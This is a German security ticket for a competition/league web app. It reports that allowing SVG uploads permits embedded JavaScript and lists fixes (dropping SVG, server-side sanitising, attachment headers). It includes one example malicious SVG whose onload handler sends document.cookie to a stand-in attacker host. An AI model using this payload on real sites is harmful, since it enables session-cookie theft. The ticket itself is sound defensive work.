# TICKET-20260527-SEC005: SVG-Upload ermöglicht eingebettetes JavaScript

**Datum:** 2026-05-27
**Typ:** Security
**Priorität:** Mittel
**Status:** Open

## Beschreibung

SVG-Dateien werden bei Logo- und Datei-Uploads als erlaubter Typ akzeptiert:

```python
# backend/wettkampf/api.py:225
allowed = {'image/jpeg', 'image/png', 'image/webp', 'image/svg+xml', 'image/gif'}
```

SVG ist XML und kann `<script>`-Tags sowie Inline-Event-Handler (`onload`, `onclick` etc.) enthalten. Wenn ein Benutzer eine präparierte SVG-Datei hochlädt und ein anderer Benutzer die Datei direkt im Browser öffnet (über die `/media/`-URL), wird das eingebettete Script ausgeführt.

Beispiel einer schädlichen SVG:
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://angreifer.de/?c='+document.cookie)">
  <rect width="100" height="100"/>
</svg>
```

Da Logos auf der öffentlichen Liga-Seite via `<img src="/media/...">` eingebettet werden, ist die Ausführungsgefahr dort gering. Kritischer ist der direkte Zugriff auf die Datei-URL (Liga-Dateien), da die Datei dort als eigenständiges Dokument geöffnet wird.

## Akzeptanzkriterien

- Option A: SVG aus den erlaubten Upload-Typen entfernen (Logo: JPG/PNG/WebP/GIF; Dateien: PDF/JPG/PNG/WebP/GIF)
- Option B: Hochgeladene SVGs werden serverseitig bereinigt (Script-Tags und Event-Handler entfernt, z.B. mit `svglib` oder `lxml`)
- Der `Content-Disposition: attachment`-Header für Liga-Dateien wird gesetzt, damit der Browser Dateien herunterlädt statt sie im Browser zu öffnen

---
## Claude's Notizen / Ausführung
*(Claude, bitte dokumentiere hier deine Lösungsansätze und ändere den Status oben auf 'In Progress' und am Ende auf 'Done')*
